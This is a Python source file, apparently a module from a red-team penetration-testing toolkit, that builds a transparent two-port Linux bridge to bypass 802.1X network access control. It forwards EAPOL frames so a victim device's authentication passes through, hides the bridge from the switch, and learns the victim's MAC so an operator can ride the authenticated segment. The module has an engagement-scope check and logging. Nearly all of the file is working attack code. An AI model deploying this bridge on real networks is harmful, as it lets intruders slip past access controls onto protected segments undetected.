# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""The two-port inline bridge — 802.1X / NAC-bypass.

Inserted between a victim device and its wall port, a transparent bridge lets the
victim's 802.1X authentication pass straight through — the switch sees only the
victim's MAC, not a new device — so the operator can ride the segment the victim
authenticated onto. This builds that bridge across the two Ethernet ports: a
Linux bridge with no address of its own, forwarding the EAPOL group address so
the handshake crosses, leaving the device invisible on the wire.

Scope-gated like every transmitting module: the core authorises the target
network before the bridge is built (fail-closed, logged), so it cannot be
inserted onto a network the engagement does not cover.

The bridge, its EAPOL transparency and the victim-MAC learning are built and
checked on the emulator. The piggyback onto the authenticated segment, and a real
802.1X switch to bypass, need a NAC the emulator has no model of — flagged
honestly, not faked.
"""
import re
import shutil
import subprocess

from .module import Module, ModuleError, register

# bridge group_fwd_mask bit for 01:80:c2:00:00:03 (the EAPOL / PAE group
# address): forwarding it is what lets the victim's 802.1X cross the bridge.
EAPOL_FWD = 8


def plan(wall, victim, br):
    """the `ip` commands to raise a transparent bridge of @wall and @victim (no
    address of its own; forwarding EAPOL)."""
    return [
        ["ip", "link", "add", "name", br, "type", "bridge",
         "group_fwd_mask", str(EAPOL_FWD)],
        ["ip", "link", "set", wall, "master", br],
        ["ip", "link", "set", victim, "master", br],
        ["ip", "link", "set", wall, "up"],
        ["ip", "link", "set", victim, "up"],
        ["ip", "link", "set", br, "up"],
    ]


def teardown(wall, victim, br):
    """the `ip` commands to remove the bridge and free its ports."""
    return [
        ["ip", "link", "set", wall, "nomaster"],
        ["ip", "link", "set", victim, "nomaster"],
        ["ip", "link", "del", br],
    ]


def parse_fdb(lines, victim_iface):
    """the MACs dynamically learnt on @victim_iface from `bridge fdb show`
    output — the victim(s) on the wire. The port's own address shows as a
    ``permanent`` / ``self`` entry; those are skipped, so only addresses the
    bridge learnt from frames crossing the victim port remain."""
    out = []
    for ln in lines:
        low = ln.strip().lower()
        if "permanent" in low or "self" in low:        # the port's own MAC
            continue
        m = re.match(r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})\s+dev\s+(\S+)", low)
        if m and m.group(2) == victim_iface \
                and m.group(1) != "00:00:00:00:00:00":
            out.append(m.group(1))
    return out


@register
class InlineBridge(Module):
    NAME = "inline-bridge"
    SIDE = "red"
    INTERFACES = ()                 # it takes two named wired ports by config
    TRANSMITS = True

    def __init__(self, core):
        super().__init__(core)
        self._wall = None
        self._victim = None
        self._br = "pombr0"
        self._net = None            # the authorised target network (scope gate)
        self._up = False

    def configure(self, wall=None, victim=None, bridge=None, net=None):
        if self.running():
            raise ModuleError("inline-bridge: configure it before starting it")
        if wall is not None:
            self._wall = wall
        if victim is not None:
            self._victim = victim
        if bridge is not None:
            self._br = bridge
        if net is not None:
            self._net = net

    def start(self):
        if self.running():
            return
        if not shutil.which("ip"):
            raise ModuleError("inline-bridge: ip not found")
        if not self._wall or not self._victim:
            raise ModuleError("inline-bridge: configure the wall and victim "
                              "ports first")
        if self._wall == self._victim:
            raise ModuleError("inline-bridge: the wall and victim ports must "
                              "differ")
        if not self._net:
            raise ModuleError("inline-bridge: configure the target net (the "
                              "segment the engagement authorises)")
        # the core decides, once, whether this network may be touched
        ok, why = self.core.authorize_transmit("net", self._net, self.NAME)
        if not ok:
            raise ModuleError(f"inline-bridge: {why}")
        for cmd in plan(self._wall, self._victim, self._br):
            r = subprocess.run(cmd, capture_output=True, text=True)
            if r.returncode:
                self._teardown()
                raise ModuleError(f"inline-bridge: {' '.join(cmd)}: "
                                  f"{r.stderr.strip()}")
        self._up = True
        self.core.log_event(event="bridge.start", wall=self._wall,
                            victim=self._victim, bridge=self._br, net=self._net)

    def stop(self):
        if not self._up:
            return
        self._teardown()
        self.core.log_event(event="bridge.stop", bridge=self._br)

    def _teardown(self):
        for cmd in teardown(self._wall, self._victim, self._br):
            subprocess.run(cmd, capture_output=True, text=True)
        self._up = False

    def running(self):
        return self._up

    def victim_mac(self):
        """the MAC learnt on the victim-side port, if the bridge is up"""
        if not self._up or not shutil.which("bridge"):
            return None
        r = subprocess.run(["bridge", "fdb", "show"], capture_output=True,
                           text=True)
        if r.returncode:
            return None
        macs = parse_fdb(r.stdout.splitlines(), self._victim)
        return macs[0] if macs else None

    def status(self):
        return {"up": self._up, "wall": self._wall, "victim": self._victim,
                "bridge": self._br, "net": self._net,
                "eapol_forwarded": self._up, "victim_mac": self.victim_mac()}
